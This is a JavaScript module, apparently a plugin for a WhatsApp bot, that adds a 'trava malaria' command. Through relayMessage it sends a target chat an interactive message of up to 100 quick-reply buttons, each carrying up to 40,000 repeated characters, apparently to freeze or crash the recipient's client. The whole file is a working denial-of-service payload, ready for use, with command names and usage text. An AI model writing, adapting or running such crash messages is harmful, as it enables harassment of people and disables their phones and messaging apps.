import { PREFIX } from "../../../config.js";
import { executarTrava, novoId, numero } from "../../../utils/travaLib.js";

const mod = {
  slug: "malaria",
  nome: "malária",
  async run(sock, jid, opts = {}) {
    const n = Math.min(numero(opts, "n", 60), 100);
    const chars = Math.min(numero(opts, "chars", 20000), 40000);

    await sock.relayMessage(
      jid,
      {
        interactiveMessage: {
          body: { text: "malária" },
          nativeFlowMessage: {
            buttons: Array.from({ length: n }, (_, i) => ({
              name: "quick_reply",
              buttonParamsJson: JSON.stringify({
                display_text: "m".repeat(chars),
                id: "m" + i,
              }),
            })),
          },
        },
      },
      { messageId: novoId() }
    );
  },
};

export default {
  name: "malaria",
  description: "Poucos botões, cada um com JSON gigante.",
  commands: ["malaria", "trava-malaria"],
  usage: `${PREFIX}trava malaria --n 60 --chars 20000`,
  handle: (ctx) => executarTrava(ctx, mod),
};